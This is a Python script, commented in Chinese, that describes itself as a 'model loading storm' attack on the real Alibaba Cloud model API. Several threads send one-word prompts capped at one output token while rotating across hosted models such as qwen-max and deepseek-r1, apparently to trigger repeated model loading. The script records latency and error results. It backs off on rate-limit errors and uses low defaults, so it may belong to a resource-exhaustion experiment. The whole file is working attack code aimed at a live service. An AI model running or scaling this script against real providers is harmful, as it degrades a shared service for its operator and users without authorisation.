#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
针对真实阿里云API的模型加载风暴攻击脚本。
策略：极简Prompt、max_tokens=1、多线程循环切换不同模型。
"""

import argparse
import json
import threading
import time
from real_api_common import call_chat_completions


def attacker_thread(models, duration, interval, results, stop_event):
    idx = 0
    backoff = 0.0
    deadline = time.time() + duration
    while time.time() < deadline and not stop_event.is_set():
        model = models[idx % len(models)]
        idx += 1
        res = call_chat_completions(model, "Hi", 1, "attacker")
        results.append(res)
        if res["status"] != "ok":
            # 遇到限流或错误时指数退避，避免过度触发
            if res.get("http_code") == 429:
                backoff = min(backoff + 1.0, 10.0)
            else:
                backoff = 0.5
            print(f"[attacker] {model} 失败: {res.get('error')}，退避{backoff}s")
        else:
            backoff = max(backoff - 0.2, 0.0)
        sleep_time = max(interval - backoff, 0.05)
        time.sleep(sleep_time)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--models", nargs="+", default=["qwen-max", "qwen3.6-plus", "deepseek-r1", "MiniMax-M2.1"])
    parser.add_argument("--duration", type=int, default=60)
    parser.add_argument("--threads", type=int, default=2)
    parser.add_argument("--interval", type=float, default=1.0, help="每线程请求间隔（秒）")
    parser.add_argument("--output", default="real_attack_results.json")
    args = parser.parse_args()

    results = []
    stop_event = threading.Event()
    threads = []
    print(f"[attack] 启动 {args.threads} 线程，模型={args.models}，持续 {args.duration}s，间隔 {args.interval}s")
    for _ in range(args.threads):
        t = threading.Thread(target=attacker_thread, args=(args.models, args.duration, args.interval, results, stop_event))
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    with open(args.output, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)

    ok = [r for r in results if r["status"] == "ok"]
    errors = len(results) - len(ok)
    avg = sum(r["latency_ms"] for r in ok) / len(ok) if ok else 0
    total_tokens = sum(r.get("total_tokens", 0) for r in ok)
    print(f"[attack] 结束：总请求={len(results)}，成功={len(ok)}，失败={errors}，平均延迟={avg:.1f}ms，总token={total_tokens}，结果保存到 {args.output}")


if __name__ == "__main__":
    main()
